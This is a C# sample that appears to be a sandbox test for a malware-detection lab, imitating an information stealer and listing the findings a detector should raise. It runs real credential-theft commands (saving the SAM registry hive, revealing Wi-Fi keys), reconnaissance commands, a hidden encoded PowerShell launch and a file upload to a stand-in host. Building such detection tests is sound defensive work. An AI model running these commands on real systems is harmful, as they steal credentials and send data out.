// An information stealer in one sample: it takes secrets, looks around, and sends a file away.
// Harmless: it copies the password store to a throwaway file, writes a placeholder, reads settings,
// and uploads one fake file to the fake internet. Nothing leaves the PC; the VM is reset.
// "reg save hklm\sam" needs admin, but is recorded and detected even when it fails.
// Expected findings: Password theft (credential_theft), Reads Wi-Fi passwords, Studies the PC
// (recon), Hidden or remote script, Sends test-folder files away (exfil).
using System;
using System.IO;
using System.Net;
using System.Text;

static class Program
{
    static void Main()
    {
        Lab.Check();
        string temp = Path.GetTempPath();
        // 1. Copy the Windows password store, and a browser's saved-password file.
        Lab.Run("reg.exe", "save hklm\\sam \"" + Path.Combine(temp, "sam.save") + "\" /y");
        File.WriteAllText(Path.Combine(temp, "Login Data"), "sandbox lab placeholder");
        // 2. Read the saved Wi-Fi passwords.
        Lab.Run("netsh.exe", "wlan show profile name=* key=clear");
        // 3. Look around the PC, the way attackers do before they decide what to do next.
        foreach (var command in new[] {
                     new[] { "whoami.exe", "/all" }, new[] { "systeminfo.exe", "" },
                     new[] { "ipconfig.exe", "/all" }, new[] { "net.exe", "user" },
                     new[] { "netstat.exe", "-ano" } })
            Lab.Run(command[0], command[1]);
        // 4. Run a hidden PowerShell command (only prints a line here).
        string encoded = Convert.ToBase64String(Encoding.Unicode.GetBytes("Write-Output 'sandbox lab'"));
        Lab.Run("powershell.exe", "-NoProfile -WindowStyle Hidden -EncodedCommand " + encoded);
        // 5. Send one file of the test folder to the (fake) internet.
        string file = Path.Combine(Lab.Folder, @"Documents\Contacts.csv");
        using (var web = new WebClient()) web.UploadFile("http://files.share-example.org/upload", file);
    }
}
